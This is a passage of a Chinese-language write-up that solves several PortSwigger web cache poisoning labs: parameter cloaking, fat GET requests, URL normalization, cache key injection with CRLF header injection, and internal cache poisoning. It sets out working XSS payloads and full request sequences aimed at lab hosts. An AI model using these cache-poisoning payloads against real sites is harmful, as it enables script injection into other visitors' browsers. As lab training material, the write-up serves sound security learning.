在响应包里，有个Set-Cookie头，这个是后端返回来的值，且值为我们传进去的utm_content的值

再来看看检测的结果

[![](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211758051.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211758051.png)

可以看到，后端返回的`Set-Cookie`的值不是`q`，而是`akzldka`。这个就是ruby on rails的一个特性，会将`;`当做分割符号，同时如果存在多个相同的参数名，最终会取最后一个参数的值。所以这里最终向后端传入的`utm_content`的值就为`akzldka`。最重要的是，`utm_content`还不是缓存键

再来看响应包里有个`/js/geolocate.js?callback=setCountryCookie`

发现可以通过修改`callback`的值来修改返回的内容

[![image-20231021180235144](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211802248.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211802248.png "image-20231021180235144")

所以接下来，我们要做的就是，利用缓存器和后端的解析差异，进行缓存投毒，修改`/js/geolocate.js?callback=`返回的内容

payload如下

```bash
/js/geolocate.js?callback=setCountryCookie&utm_content=1;callback=alert(1)
```

[![image-20231021180533961](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211805053.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211805053.png "image-20231021180533961")

当再次访问`/js/geolocate.js?callback=setCountryCookie`时，就会命中缓存

[![image-20231021180601211](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211806304.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211806304.png "image-20231021180601211")

原理其实就是缓冲器看到的和后端看到的不一样，从而造成的隐藏参数缓存投毒。

需要修改一下payload，否则弹不了窗

```
/js/geolocate.js?callback=setCountryCookie&utm_content=1aaa;callback=alert(1)%3bsetCountryCookie
```

[![image-20231021182247781](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211822872.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211822872.png "image-20231021182247781")

[![image-20231021182324320](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211823389.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211823389.png "image-20231021182324320")

[![image-20231021182315460](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211823549.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310211823549.png "image-20231021182315460")

## 通过Fat GET 请求造成 Web 缓存中毒

> 该实验室容易受到[网络缓存中毒的](https://portswigger.net/web-security/web-cache-poisoning)影响。它接受`GET`且具有body的请求，但不将body包含在缓存键中。用户经常使用 Chrome 访问该网站的主页。
>
> `alert(1)`要解决该实验室问题，请使用在受害者浏览器中 执行的响应来毒害缓存。

有个callback参数，可以设置响应包

[![image-20231021201503019](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212015129.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212015129.png "image-20231021201503019")

响应包可控

[![image-20231021201519311](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212015410.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212015410.png "image-20231021201519311")

同时他还接受body里的值，且优先级高于get查询参数里的

[![image-20231021201728097](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212017199.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212017199.png "image-20231021201728097")

再访问`/js/geolocate.js?callback=setCountryCookie`后，会命中缓存

[![image-20231021201753983](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212017076.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212017076.png "image-20231021201753983")

从而造成xss

[![image-20231021201816939](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212018043.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212018043.png "image-20231021201816939")

## URL 规范化

> 此实验室包含一个 XSS 漏洞，由于浏览器 URL 编码，该漏洞无法直接利用。
>
> 要解决该实验室问题，请利用缓存的规范化过程来利用此漏洞。`alert(1)`找到 XSS 漏洞并注入将在受害者浏览器中执行的有效负载。然后，将恶意 URL 传递给受害者。

访问的路径会在响应包中有显示

[![image-20231021210117198](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212101296.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212101296.png "image-20231021210117198")

如果构造如下payload，就会造成xss

```
/raaa<p><script>alert(1)</script></p>
```

[![image-20231021210230179](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212102283.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212102283.png "image-20231021210230179")

show response in browers

[![image-20231021210315254](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212103341.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212103341.png "image-20231021210315254")

但是，如果我们直接访问这个url的话，浏览器会自动进行url编码，导致这个xss无法成功

[![image-20231021210420837](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212104925.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212104925.png "image-20231021210420837")

但是这里其实还是可以xss的，因为url编码是浏览器做的事情，缓存器将url编码前和url编码后的查询字符串看做是同一个缓存键，所以，即使浏览器会将其编码再访问，获得的响应还是url编码前的内容

如

[![image-20231021210735383](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212107480.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212107480.png "image-20231021210735383")

编码后的

[![image-20231021210748003](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212107090.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212107090.png "image-20231021210748003")

这个时候再访问相同的链接，也可以造成xss

[![image-20231021210843367](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212108458.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310212108458.png "image-20231021210843367")

然后先投毒，再给受害者发送`http://0ad300140309374d8133937e001a0080.web-security-academy.net/raaa%3Cp%3E%3Cscript%3Ealert(1)%3C/script%3E%3C/p%3E`即可成功解决lab

## 缓存密钥注入

> 该实验室包含多个独立漏洞，包括缓存密钥注入。用户经常使用 Chrome 访问该网站的主页。
>
> 要解决该实验室问题，请结合漏洞`alert(1)`在受害者的浏览器中执行。请注意，您需要使用`Pragma: x-get-cache-key`标头才能完成本实验。

访问`/`会看到他会302跳转

[![image-20231022105002131](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221050281.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221050281.png "image-20231022105002131")

跳转之后他会再次302跳转，只是会在`?`前添加一个`/`，且会命中缓存

[![image-20231022105033899](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221050993.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221050993.png "image-20231022105033899")

同时会在页面显示，但是这里的页面是无缓存的。所以如果要通过影响响应包的内容，只有通过第二次跳转来控制

[![image-20231022105153694](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221051805.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221051805.png "image-20231022105153694")

而且可以知道的是，`?lang=en`是在缓存键里的。那么就需要找一个非缓存键的参数

用param miner扫描一下，又是老熟人:`utm_content`

[![image-20231022105408556](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221054651.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221054651.png "image-20231022105408556")

将其添加到`/login?lang=en`后面

[![image-20231022105532770](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221055875.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221055875.png "image-20231022105532770")

再次访问，可以命中缓存

[![image-20231022105557587](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221055680.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221055680.png "image-20231022105557587")

但是如果我想通过这种方式来进行xss的话，会有waf拦截

[![image-20231022110548238](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221105340.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221105340.png "image-20231022110548238")

[![image-20231022110552816](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221105901.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221105901.png "image-20231022110552816")

所以得换种方式了

再看

[![image-20231022110626659](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221106763.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221106763.png "image-20231022110626659")

同时修改lang的值也会改变这里src的值

[![image-20231022113037825](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221130926.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221130926.png "image-20231022113037825")

如果将cors的值修改为1，那么就会使用origin的值

[![image-20231022113148548](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221131644.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221131644.png "image-20231022113148548")

而且从响应包里的`X-Cache-Key`可以得出存在缓存键注入

即，访问`/js/localize.js?lang=enaa?&cors=1$$origin=123`，会命中相同的缓存

修改origin的值，利用CRLF修改响应包，来造成xss

这里要注意控制$$的数量，才能成功命中缓存

经过测试，查询里的两个`$`对应着origin里的四个`$`

```
Origin: 123%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)
```

[![image-20231022121809114](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221218211.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221218211.png "image-20231022121809114")

再访问`/js/localize.js?lang=en?cors=1$$origin=x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)$$`可以命中相同的缓存

[![image-20231022121819664](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221218752.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221218752.png "image-20231022121819664")

为了让cors的值为1,可以在后面加上`#`来阻隔后面固定添加的`cors=0`

利用这一点，来进行xss

现在利用点弄清楚了，需要回到开头，对`/login?lang=en`进行缓存投毒。在前面我们知道，可以修改参数lang后面的值，来修改对这个js文件的引入

所以只需要发送一下请求包，即可对`/login?lang=en`进行投毒

需要进行一次url编码

%23就是`#`是为了让页面自动添加的cors=0失效

```
GET /login?lang=en?utm_content=x%26cors=1$$origin=x%250d%250aContent-Length:%25208%250d%250a%250d%250aalert(1)$$%23
```

[![image-20231022123228468](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221232571.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221232571.png "image-20231022123228468")

所以攻击步骤就是，先发包对js文件进行投毒

```
GET /js/localize.js?lang=en?utm_content=z&cors=1 HTTP/2
Host: 0a62005e04b2c01c82ddcef500520093.web-security-academy.net
Origin: x%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)$$$$
```

[![image-20231022122014374](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221220466.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221220466.png "image-20231022122014374")

然后再发包对`/login?lang=en`进行投毒

```
GET /login?lang=en?utm_content=x%26cors=1$$origin=x%250d%250aContent-Length:%25208%250d%250a%250d%250aalert(1)$$%23
```

再访问主页的时候，就会弹窗

[![image-20231022123501100](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221235210.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221235210.png "image-20231022123501100")

[![image-20231022123517154](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221235247.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221235247.png "image-20231022123517154")

## 内部缓存中毒

> 该实验室容易受到[网络缓存中毒的](https://portswigger.net/web-security/web-cache-poisoning)影响。它使用多层缓存。用户经常使用 Chrome 访问该网站的主页。
>
> 要解决该实验室问题，请毒害内部缓存，以便主页`alert(document.cookie)`在受害者的浏览器中执行。

添加`X-Forwarded-Host: exploit-0a0100df03f51a66804607ac011b004a.exploit-server.net`标头的时候，响应包里对静态资源文件的请求会发发生变化

[![image-20231022163857478](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221640576.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221640576.png "image-20231022163857478")

但是对`/js/geolocate.js?callback=loadCountry`的请求不会变

[![image-20231022164305421](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221643521.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221643521.png "image-20231022164305421")

多次发送，直到他内部缓存的此连接被exploit的url覆盖

经过多次发送后，对`/js/geolocate.js?callback=loadCountry`的请求也被覆盖

[![image-20231022164655552](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221646646.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221646646.png "image-20231022164655552")

然后修改一下exploit服务器上的返回内容，进行xss

[![image-20231022165246548](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221652633.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221652633.png "image-20231022165246548")

[![image-20231022175346277](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221753370.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202310221753370.png "image-20231022175346277")

如果一个靶机一直不行的话，就新开个靶机再这样尝试即可
